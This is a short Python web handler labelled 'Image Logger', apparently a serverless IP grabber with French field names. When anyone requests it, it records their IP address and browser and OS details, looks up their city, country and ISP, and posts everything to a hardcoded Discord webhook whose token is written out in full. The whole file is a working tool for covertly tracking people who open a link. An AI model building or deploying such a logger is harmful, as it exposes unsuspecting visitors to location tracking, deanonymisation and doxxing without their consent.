import requests
from http.server import BaseHTTPRequestHandler
from httpagentparser import http_agent_parser

webhook = 'https://discord.com/api/webhooks/1579118676525719753/M1bITkLmIbWDV9p8n1GLwmyu33glRx1UyIKHEf7V0Hzn7tmoQz7TsoNgdY9we6nhWkqH'

class handler(BaseHTTPRequestHandler):
    def do_GET(self):
        ip = self.headers.get('X-Forwarded-For', self.client_address[0])
        ua = self.headers.get('User-Agent', 'Unknown')
        parsed = http_agent_parser(ua)

        try:
            ip_info = requests.get(f'http://ip-api.com/json/{ip}').json()
        except:
            ip_info = {'city': 'Unknown', 'country': 'Unknown', 'isp': 'Unknown'}

        embed = {
            "title": "Image Logger",
            "color": 0x00ff00,
            "fields": [
                {"name": "IP", "value": str(ip), "inline": True},
                {"name": "Ville", "value": str(ip_info.get('city', 'Unknown')), "inline": True},
                {"name": "Pays", "value": str(ip_info.get('country', 'Unknown')), "inline": True},
                {"name": "Navigateur", "value": str(parsed.get('browser', {}).get('family', 'Unknown')), "inline": True},
                {"name": "OS", "value": str(parsed.get('os', {}).get('family', 'Unknown')), "inline": True},
                {"name": "ISP", "value": str(ip_info.get('isp', 'Unknown')), "inline": True}
            ]
        }

        requests.post(webhook, json={"embeds": [embed]})
        self.send_response(200)
        self.send_header('Content-Type', 'text/plain')
        self.end_headers()
        self.wfile.write(b'OK')   
